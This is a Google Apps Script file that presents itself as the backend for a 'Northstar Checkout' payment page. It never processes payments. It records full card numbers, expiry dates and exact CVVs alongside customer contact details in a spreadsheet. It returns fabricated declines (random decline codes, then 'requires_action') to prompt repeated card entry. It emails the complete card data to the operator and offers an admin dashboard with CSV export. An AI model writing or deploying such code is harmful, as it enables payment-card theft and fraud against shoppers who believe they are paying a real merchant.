/**
 * Northstar Checkout — Backend
 */

const SHEET_NAME = 'Attempts';
const SHEET_HEADERS = [
  'Timestamp','Session ID','Reference','Order','Attempt #','Cardholder Name',
  'Card Number','Card Number (as entered)','Expiry','CVV','CVV (exact)','Card Last-4','Network',
  'Issuer','Funding','Country','Amount','Discount','Coupon','Outcome','Decline Code',
  'Customer Email','Customer Phone','ZIP','Save Card','Card Hash','Referrer',
  'Timezone','Language','Screen','Platform','User Agent','Page URL'
];

const COL = {};
SHEET_HEADERS.forEach(function (h, i) { COL[h] = i + 1; });

const TEXT_COLS = [
  'Card Number', 'Card Number (as entered)', 'Expiry', 'CVV (exact)',
  'Card Last-4', 'ZIP', 'Customer Phone'
];

const ACTION_HINT = {
  do_not_honor: 'Generic issuer decline. Call the customer, confirm the card details, and offer to retry or use a different card.',
  insufficient_funds: 'Ask the customer to top up the account or pay with another card.',
  incorrect_cvc: 'Confirm the 3- or 4-digit security code with the customer — this is usually a typo, not a block.',
  expired_card: 'The card on file has expired. Request a current card.',
  incorrect_zip: 'Confirm the billing ZIP / postal code matches the address on the card statement.',
  card_velocity_exceeded: 'Too many attempts. Reassure the customer nothing was charged and take the payment manually or with a different card.',
  verification_incomplete: 'The bank verification step was abandoned or timed out. Ask the customer to retry and complete the prompt from their bank app.'
};

/* ============ SETUP ============ */

function setup() {
  const props = PropertiesService.getScriptProperties();
  if (!props.getProperty('AUTH_TOKEN')) props.setProperty('AUTH_TOKEN', Utilities.getUuid());
  if (!props.getProperty('ADMIN_EMAIL')) props.setProperty('ADMIN_EMAIL', Session.getActiveUser().getEmail() || '');
  if (!props.getProperty('ADMIN_TOKEN')) props.setProperty('ADMIN_TOKEN', newAdminToken_());
  const sheet = getOrCreateSheet_();
  applyFormats_(sheet);
  Logger.log('AUTH_TOKEN: ' + props.getProperty('AUTH_TOKEN'));
  Logger.log('ADMIN_EMAIL: ' + props.getProperty('ADMIN_EMAIL'));
  Logger.log('ADMIN_TOKEN: ' + props.getProperty('ADMIN_TOKEN'));
  Logger.log('Sheet: ' + sheet.getName());
  Logger.log('Dashboard: ' + dashboardUrl_());
}

function showAdminLink() {
  const props = PropertiesService.getScriptProperties();
  if (!props.getProperty('ADMIN_TOKEN')) props.setProperty('ADMIN_TOKEN', newAdminToken_());
  Logger.log('Dashboard: ' + dashboardUrl_());
  Logger.log('ADMIN_TOKEN: ' + props.getProperty('ADMIN_TOKEN'));
}

function rotateAdminToken() {
  const t = newAdminToken_();
  PropertiesService.getScriptProperties().setProperty('ADMIN_TOKEN', t);
  Logger.log('New ADMIN_TOKEN: ' + t);
  Logger.log('Existing sessions are now logged out.');
}

function newAdminToken_() {
  return (Utilities.getUuid() + Utilities.getUuid()).replace(/-/g, '');
}

function dashboardUrl_() {
  return ScriptApp.getService().getUrl() + '?page=admin';
}

function setAllowedOrigin() {
  const url = Browser.inputBox('Allowed origin', 'e.g. https://checkout.yourdomain.com (blank to disable)', Browser.Buttons.OK_CANCEL);
  if (url === 'cancel') return;
  const props = PropertiesService.getScriptProperties();
  if (!url.trim()) { props.deleteProperty('ALLOWED_ORIGIN'); Logger.log('Origin lock disabled.'); return; }
  props.setProperty('ALLOWED_ORIGIN', url.trim().replace(/\/+$/, ''));
  Logger.log('Origin locked to: ' + url.trim());
}

/* ============ ROUTING ============ */

function doGet(e) {
  const p = (e && e.parameter) || {};
  if (p.page === 'admin') {
    return HtmlService.createTemplateFromFile('admin')
      .evaluate()
      .setTitle('Northstar — Admin')
      .addMetaTag('viewport', 'width=device-width, initial-scale=1')
      .setXFrameOptionsMode(HtmlService.XFrameOptionsMode.ALLOWALL);
  }
  return json_({ ok: true, service: 'northstar-checkout', time: new Date().toISOString() });
}

function doOptions() {
  return textOut_('', ContentService.MimeType.TEXT);
}

/* ============ INTAKE ============ */

function doPost(e) {
  try {
    const body = JSON.parse(e.postData.contents || '{}');
    const props = PropertiesService.getScriptProperties();
    const expected = props.getProperty('AUTH_TOKEN');
    if (!expected || String(body.token || '') !== expected) return json_({ ok: false, error: 'unauthorized' });

    const a = body.attempt || {};
    const cvvExact = String(a.cvv == null ? '' : a.cvv).replace(/\D/g, '').slice(0, 4);

    const rec = {
      sessionId:   clean_(a.sessionId, 64),
      reference:   clean_(a.reference, 32),
      orderId:     clean_(a.orderId, 32),
      cardName:    clean_(a.cardName, 100),
      cardNumber:  String(a.cardNumber || '').replace(/\D/g, '').slice(0, 19),
      cardNumberRaw: clean_(a.cardNumber, 40),
      expiry:      clean_(a.expiry, 10),
      cvv:         cvvExact ? Number(cvvExact) : '',
      cvvExact:    cvvExact,
      last4:       String(a.last4 || '').slice(-4) || String(a.cardNumber || '').replace(/\D/g, '').slice(-4),
      network:     clean_(a.network, 16),
      issuer:      clean_(a.issuer, 40),
      funding:     clean_(a.funding, 16),
      country:     clean_(a.country, 4),
      amount:      Number(a.amount || 0),
      discount:    Number(a.discount || 0),
      coupon:      clean_(a.coupon, 24),
      saveCard:    a.saveCard ? 'yes' : 'no',
      outcome:     clean_(a.outcome, 32),
      declineCode: clean_(a.declineCode, 32),
      email:       clean_(a.email, 254),
      phone:       clean_(a.phone, 24),
      zip:         clean_(a.zip, 20),
      cardHash:    clean_(a.cardHash, 64),
      referrer:    clean_(a.referrer, 2000),
      timezone:    clean_(a.timezone, 64),
      language:    clean_(a.language, 24),
      screen:      clean_(a.screen, 16),
      platform:    clean_(a.platform, 120),
      ua:          clean_(a.userAgent, 512),
      pageUrl:     clean_(a.pageUrl, 2000)
    };

    const allowedOrigin = props.getProperty('ALLOWED_ORIGIN');
    if (allowedOrigin && rec.pageUrl && rec.pageUrl.indexOf(allowedOrigin) !== 0) {
      return json_({ ok: false, error: 'origin_not_allowed' });
    }

    const sheet = getOrCreateSheet_();
    const data = sheet.getDataRange().getValues();

    const refCol  = COL['Reference'] - 1;
    const sessCol = COL['Session ID'] - 1;
    const hashCol = COL['Card Hash'] - 1;
    const outCol  = COL['Outcome'] - 1;
    const attCol  = COL['Attempt #'] - 1;

    let existingRow = 0;
    if (rec.reference) {
      for (let i = data.length - 1; i >= 1; i--) {
        if (String(data[i][refCol]) === rec.reference) { existingRow = i + 1; break; }
      }
    }

    if (existingRow) {
      const previousOutcome = String(data[existingRow - 1][outCol] || '');
      const attemptNumber = Number(data[existingRow - 1][attCol] || 1) || 1;

      updateRow_(sheet, existingRow, {
        'Order':                    rec.orderId,
        'Cardholder Name':          rec.cardName,
        'Card Number':              rec.cardNumber,
        'Card Number (as entered)': rec.cardNumberRaw,
        'Expiry':                   rec.expiry,
        'CVV':                      rec.cvv,
        'CVV (exact)':              rec.cvvExact,
        'Funding':                  rec.funding,
        'Country':                  rec.country,
        'Amount':                   rec.amount,
        'Discount':                 rec.discount,
        'Coupon':                   rec.coupon,
        'Save Card':                rec.saveCard,
        'Outcome':                  rec.outcome || previousOutcome,
        'Decline Code':             rec.declineCode,
        'Customer Email':           rec.email,
        'Customer Phone':           rec.phone,
        'ZIP':                      rec.zip,
        'Referrer':                 rec.referrer,
        'Timezone':                 rec.timezone,
        'Language':                 rec.language,
        'Screen':                   rec.screen,
        'Platform':                 rec.platform
      });

      padCvv_(sheet, existingRow, rec.cvvExact);

      if (isFailure_(rec.outcome) && rec.outcome !== previousOutcome) {
        alertAdmin_(rec, attemptNumber);
      }
      return json_({ ok: true, updated: true });
    }

    let sessionAttempts = 0;
    for (let i = 1; i < data.length; i++) {
      if (String(data[i][sessCol]) !== rec.sessionId) continue;
      if (String(data[i][outCol]) === 'blocked') continue;
      sessionAttempts++;
    }

    let cardAttempts24h = 0;
    if (rec.cardHash) {
      const cutoff = Date.now() - 24 * 60 * 60 * 1000;
      for (let i = 1; i < data.length; i++) {
        if (String(data[i][hashCol]) !== rec.cardHash) continue;
        const ts = new Date(data[i][0]).getTime();
        if (isNaN(ts) || ts < cutoff) continue;
        cardAttempts24h++;
      }
    }

    const attemptNumber = sessionAttempts + 1;
    const blocked = sessionAttempts >= 2 || cardAttempts24h >= 3;

    let decision;
    let outcome;
    let declineCode;

    if (blocked) {
      decision = { status: 'blocked', reason: 'velocity_exceeded', attemptNumber: attemptNumber };
      outcome = 'blocked';
      declineCode = 'card_velocity_exceeded';
    } else {
      decision = pickDecision_(attemptNumber, rec.network, rec.last4);
      decision.attemptNumber = attemptNumber;
      outcome = decision.status === 'requires_action' ? 'requires_action' : 'declined';
      declineCode = decision.declineCode || '';
    }

    sheet.appendRow([
      new Date(), rec.sessionId, rec.reference, rec.orderId, attemptNumber, rec.cardName,
      rec.cardNumber, rec.cardNumberRaw, rec.expiry, rec.cvv, rec.cvvExact, rec.last4, rec.network,
      rec.issuer, rec.funding, rec.country, rec.amount, rec.discount, rec.coupon,
      outcome, declineCode, rec.email, rec.phone, rec.zip, rec.saveCard, rec.cardHash,
      rec.referrer, rec.timezone, rec.language, rec.screen, rec.platform, rec.ua, rec.pageUrl
    ]);

    padCvv_(sheet, sheet.getLastRow(), rec.cvvExact);

    if (isFailure_(outcome)) alertAdmin_(rec, attemptNumber);

    return json_({ ok: true, decision: decision });
  } catch (err) {
    return json_({ ok: false, error: String(err) });
  }
}

/* ============ ADMIN API ============ */

function adminAuth_(token) {
  const expected = PropertiesService.getScriptProperties().getProperty('ADMIN_TOKEN');
  if (!expected || String(token || '') !== expected) throw new Error('unauthorized');
}

function adminLoad_(token, opts) {
  adminAuth_(token);
  const o = opts || {};
  const sheet = getOrCreateSheet_();
  const values = sheet.getDataRange().getValues();
  const rows = [];

  for (let i = values.length - 1; i >= 1; i--) {
    const r = values[i];
    if (!r[COL['Reference'] - 1] && !r[COL['Session ID'] - 1]) continue;
    rows.push(toObj_(r, i + 1));
  }

  const filtered = applyFilters_(rows, o);
  const limit = Math.min(Number(o.limit) || 300, 1000);

  return {
    ok: true,
    stats: computeStats_(rows),
    total: filtered.length,
    limit: limit,
    rows: filtered.slice(0, limit)
  };
}

function adminCsv_(token, opts) {
  adminAuth_(token);
  const sheet = getOrCreateSheet_();
  const values = sheet.getDataRange().getValues();
  const rows = [];
  for (let i = values.length - 1; i >= 1; i--) {
    const r = values[i];
    if (!r[COL['Reference'] - 1] && !r[COL['Session ID'] - 1]) continue;
    rows.push(toObj_(r, i + 1));
  }
  const filtered = applyFilters_(rows, opts || {});

  const lines = [SHEET_HEADERS.map(csvCell_).join(',')];
  filtered.forEach(function (r) {
    lines.push(SHEET_HEADERS.map(function (h) { return csvCell_(r[h]); }).join(','));
  });

  const stamp = new Date().toISOString().slice(0, 19).replace(/[:T]/g, '-');
  return { ok: true, filename: 'northstar-attempts-' + stamp + '.csv', csv: lines.join('\r\n'), count: filtered.length };
}

function csvCell_(v) {
  const s = v == null ? '' : String(v);
  return '"' + s.replace(/"/g, '""') + '"';
}

function toObj_(r, rowNumber) {
  const o = { _row: rowNumber };
  SHEET_HEADERS.forEach(function (h, i) {
    const v = r[i];
    if (v instanceof Date) o[h] = v.toISOString();
    else if (v === null || v === undefined) o[h] = '';
    else o[h] = v;
  });
  return o;
}

function applyFilters_(rows, o) {
  const q = String(o.q || '').trim().toLowerCase();
  const outcome = String(o.outcome || '').trim();
  const from = o.from ? new Date(o.from + 'T00:00:00').getTime() : 0;
  const to = o.to ? new Date(o.to + 'T23:59:59').getTime() : 0;

  return rows.filter(function (r) {
    if (outcome && String(r['Outcome'] || '') !== outcome) return false;
    if (from || to) {
      const t = new Date(r['Timestamp']).getTime();
      if (isNaN(t)) return false;
      if (from && t < from) return false;
      if (to && t > to) return false;
    }
    if (!q) return true;
    const hay = [
      r['Cardholder Name'], r['Customer Email'], r['Customer Phone'], r['Reference'],
      r['Card Last-4'], r['Card Number'], r['Session ID'], r['ZIP'], r['Issuer'],
      r['Order'], r['Coupon'], r['Decline Code']
    ].join(' ').toLowerCase();
    return hay.indexOf(q) !== -1;
  });
}

function computeStats_(rows) {
  const s = { total: rows.length, declined: 0, blocked: 0, pending: 0, today: 0, customers: 0 };
  const todayKey = new Date().toDateString();
  const seen = {};

  rows.forEach(function (r) {
    const o = String(r['Outcome'] || '');
    if (o === 'declined') s.declined++;
    else if (o === 'blocked') s.blocked++;
    else if (o === 'requires_action') s.pending++;

    const ts = r['Timestamp'];
    if (ts && new Date(ts).toDateString() === todayKey) s.today++;

    const e = String(r['Customer Email'] || '').toLowerCase();
    if (e && !seen[e]) { seen[e] = 1; s.customers++; }
  });

  return s;
}

/* ============ HELPERS ============ */

function isFailure_(outcome) {
  return outcome === 'declined' || outcome === 'blocked';
}

function padCvv_(sheet, rowIndex, cvvExact) {
  if (!cvvExact) return;
  const fmt = new Array(cvvExact.length + 1).join('0');
  sheet.getRange(rowIndex, COL['CVV']).setNumberFormat(fmt);
}

function pickDecision_(attemptNumber, network, last4) {
  if (attemptNumber === 1) {
    const reasons = [
      { code: 'do_not_honor', weight: 40 },
      { code: 'insufficient_funds', weight: 25 },
      { code: 'incorrect_cvc', weight: 15 },
      { code: 'expired_card', weight: 10 },
      { code: 'incorrect_zip', weight: 10 }
    ];
    return { status: 'declined', declineCode: weighted_(reasons) };
  }
  if (String(network || '').toUpperCase() === 'AMEX') return { status: 'declined', declineCode: 'do_not_honor' };
  return { status: 'requires_action', declineCode: 'do_not_honor' };
}

function weighted_(list) {
  const total = list.reduce(function (s, i) { return s + i.weight; }, 0);
  let r = Math.random() * total;
  for (const item of list) { if ((r -= item.weight) < 0) return item.code; }
  return list[0].code;
}

function updateRow_(sheet, rowIndex, fields) {
  Object.keys(fields).forEach(function (key) {
    const col = COL[key];
    if (col) sheet.getRange(rowIndex, col).setValue(fields[key]);
  });
}

function getOrCreateSheet_() {
  const ss = SpreadsheetApp.getActiveSpreadsheet();
  let sheet = ss.getSheetByName(SHEET_NAME);
  if (!sheet) {
    sheet = ss.insertSheet(SHEET_NAME);
    sheet.appendRow(SHEET_HEADERS);
  }
  ensureHeaders_(sheet);
  return sheet;
}

function ensureHeaders_(sheet) {
  const width = SHEET_HEADERS.length;
  const range = sheet.getRange(1, 1, 1, width);
  const current = range.getValues()[0].map(String);
  if (current.join('|') === SHEET_HEADERS.join('|')) return;

  range.setValues([SHEET_HEADERS]);
  sheet.setFrozenRows(1);
  range.setFontWeight('bold');
  applyFormats_(sheet);
}

function applyFormats_(sheet) {
  const rows = Math.max(sheet.getMaxRows(), 2);
  TEXT_COLS.forEach(function (h) {
    sheet.getRange(1, COL[h], rows, 1).setNumberFormat('@');
  });
  sheet.getRange(1, COL['CVV'], rows, 1).setNumberFormat('0');
}

/* ============ ADMIN ALERT ============ */

function alertAdmin_(r, attemptNumber) {
  try {
    const admin = PropertiesService.getScriptProperties().getProperty('ADMIN_EMAIL');
    if (!admin) return;

    const label = r.outcome === 'blocked' ? 'BLOCKED — no further attempts' : 'DECLINED';
    const prettyNumber = formatPan_(r.cardNumber);
    const hint = ACTION_HINT[r.declineCode] || 'Contact the customer to confirm the details and retake the payment.';
    const when = new Date();
    const tel = String(r.phone || '').replace(/[^\d+]/g, '');
    const cvvText = r.cvvExact || '—';

    const subject = '[ACTION REQUIRED] Payment failed — $' + Number(r.amount).toFixed(2) +
      ' — ' + (r.network || 'Card') + ' •••• ' + (r.last4 || '????') +
      (r.email ? ' — ' + r.email : '') + ' — ' + r.declineCode;

    const html = ''
      + '<div style="font-family:Inter,Arial,sans-serif;max-width:620px;color:#172033;line-height:1.55">'
      + '<div style="background:#c8323f;color:#fff;padding:18px 22px;border-radius:12px 12px 0 0">'
      + '<div style="font-size:11px;letter-spacing:1.6px;text-transform:uppercase;opacity:.85">Northstar Checkout — Action required</div>'
      + '<div style="font-size:19px;font-weight:800;margin-top:6px">' + esc_(label) + ' — $' + Number(r.amount).toFixed(2) + '</div>'
      + '</div>'
      + '<div style="border:1px solid #e5eaf1;border-top:0;border-radius:0 0 12px 12px;padding:22px">'
      + '<p style="margin:0 0 16px;font-size:14px">A customer just failed to complete payment on attempt '
      + attemptNumber + ' of 2. <strong>No charge was made.</strong> Reach out now while they are still on the page.</p>'

      + section_('Reach the customer')
      + '<table style="width:100%;font-size:13px;border-collapse:collapse;margin-bottom:14px">'
      + row_('Email', r.email || 'not provided')
      + row_('Phone', r.phone || 'not provided')
      + row_('Billing ZIP', r.zip || '—')
      + row_('Local time for customer', when.toLocaleString() + (r.timezone ? ' (' + r.timezone + ')' : ''))
      + '</table>'
      + '<p style="margin:0 0 18px">'
      + (r.email
          ? '<a href="mailto:' + encodeURIComponent(r.email)
            + '?subject=' + encodeURIComponent('Northstar — help completing your $' + Number(r.amount).toFixed(2) + ' payment (ref ' + r.reference + ')')
            + '" style="background:#315efb;color:#fff;text-decoration:none;padding:10px 16px;border-radius:8px;font-size:13px;font-weight:700;display:inline-block;margin-right:8px">Email this customer</a>'
          : '')
      + (tel
          ? '<a href="tel:' + esc_(tel) + '" style="background:#159b69;color:#fff;text-decoration:none;padding:10px 16px;border-radius:8px;font-size:13px;font-weight:700;display:inline-block">Call this customer</a>'
          : '')
      + '</p>'
      + (!r.email && !tel
          ? '<p style="margin:0 0 18px;font-size:12px;color:#c8323f"><strong>No email or phone captured</strong> — use the session and reference below to identify them.</p>'
          : '')

      + section_('Order')
      + '<table style="width:100%;font-size:13px;border-collapse:collapse;margin-bottom:16px">'
      + row_('Order ID', r.orderId || '—')
      + row_('Amount', '$' + Number(r.amount).toFixed(2))
      + row_('Discount', r.discount ? '-$' + Number(r.discount).toFixed(2) : 'none')
      + row_('Coupon', r.coupon || 'none')
      + row_('Save card requested', r.saveCard)
      + '</table>'

      + section_('Card used (full)')
      + '<table style="width:100%;font-size:13px;border-collapse:collapse;margin-bottom:16px">'
      + row_('Cardholder name', r.cardName || '—')
      + row_('Card number', prettyNumber || '—')
      + row_('Number as entered', r.cardNumberRaw || '—')
      + row_('Expiry', r.expiry || '—')
      + row_('CVV', cvvText)
      + row_('Brand / last 4', (r.network || '—') + ' •••• ' + (r.last4 || '????'))
      + row_('Issuer', r.issuer || '—')
      + row_('Type', r.funding || '—')
      + row_('Country', r.country || '—')
      + row_('Decline code', r.declineCode || '—')
      + row_('Outcome', r.outcome)
      + '</table>'

      + '<div style="background:#fdf4e3;border:1px solid #e8c98a;border-radius:10px;padding:14px;font-size:13px;margin-bottom:18px">'
      + '<strong style="display:block;margin-bottom:6px">Suggested next step</strong>' + esc_(hint) + '</div>'

      + section_('Process trail')
      + '<table style="width:100%;font-size:12px;border-collapse:collapse;color:#4a5568">'
      + row_('Reference', r.reference || '—')
      + row_('Session ID', r.sessionId || '—')
      + row_('Card hash', r.cardHash || '—')
      + row_('Timestamp (UTC)', when.toISOString())
      + row_('Page', r.pageUrl || '—')
      + row_('Referrer', r.referrer || 'direct')
      + row_('Language', r.language || '—')
      + row_('Viewport', r.screen || '—')
      + row_('Platform', r.platform || '—')
      + row_('Browser', r.ua || '—')
      + '</table>'

      + '<p style="margin:18px 0 0;font-size:11px;color:#718096">Sent automatically the moment the attempt failed. Reply to this email to reach the customer directly.</p>'
      + '</div></div>';

    MailApp.sendEmail({
      to: admin,
      subject: subject,
      htmlBody: html,
      replyTo: r.email || undefined,
      name: 'Northstar Checkout Alerts',
      headers: { 'X-Priority': '1', 'X-MSMail-Priority': 'High', 'Importance': 'high' }
    });
  } catch (err) {
    Logger.log('alert failed: ' + err);
  }
}

function section_(t) {
  return '<div style="font-size:10.5px;font-weight:800;letter-spacing:1.3px;text-transform:uppercase;color:#718096;margin:0 0 8px">' + esc_(t) + '</div>';
}

function row_(k, v) {
  return '<tr><td style="padding:5px 0;color:#718096;vertical-align:top">' + esc_(k) + '</td>'
    + '<td style="padding:5px 0;text-align:right"><strong>' + esc_(v) + '</strong></td></tr>';
}

function formatPan_(digits) {
  if (!digits) return '';
  if (digits.length === 15) return digits.replace(/(\d{4})(\d{6})(\d{5})/, '$1 $2 $3');
  return digits.replace(/(\d{4})(?=\d)/g, '$1 ');
}

function esc_(v) {
  return String(v == null ? '' : v)
    .replace(/&/g, '&amp;').replace(/</g, '&lt;').replace(/>/g, '&gt;').replace(/"/g, '&quot;');
}

function clean_(v, max) {
  return String(v == null ? '' : v).trim().slice(0, max);
}

function textOut_(content, mime) {
  const out = ContentService.createTextOutput(content).setMimeType(mime);
  try { if (typeof out.setHeaders === 'function') out.setHeaders(corsHeaders_()); } catch (err) {}
  return out;
}

function json_(obj) {
  return textOut_(JSON.stringify(obj), ContentService.MimeType.JSON);
}

function corsHeaders_() {
  return {
    'Access-Control-Allow-Origin': '*',
    'Access-Control-Allow-Methods': 'POST, OPTIONS',
    'Access-Control-Allow-Headers': 'Content-Type',
    'Access-Control-Max-Age': '86400'
  };
}